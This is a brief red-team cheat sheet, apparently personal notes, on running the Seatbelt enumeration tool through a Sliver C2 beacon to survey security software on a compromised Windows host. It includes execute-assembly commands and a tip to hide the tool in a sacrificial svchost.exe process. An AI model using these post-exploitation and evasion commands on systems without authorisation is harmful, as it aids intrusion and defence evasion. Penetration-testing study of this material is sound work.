# Seatbelt

Repo used: https://github.com/Flangvik/SharpCollection

### 1) Enumerate for security software

Armory

```
sliver (BEACON) > seatbelt -- -group=all
```

Execute-Assembly

```
sliver (BEACON) > execute-assembly /home/user/SharpCollection/NetFramework_4.0_Any/Seatbelt.exe -group=system
```

Use sacrificial process (preferred). Default is notepad.exe

```
sliver (BEACON) > execute-assembly --process svchost.exe /home/user/SharpCollection/NetFramework_4.0_Any/Seatbelt.exe -group=system
```

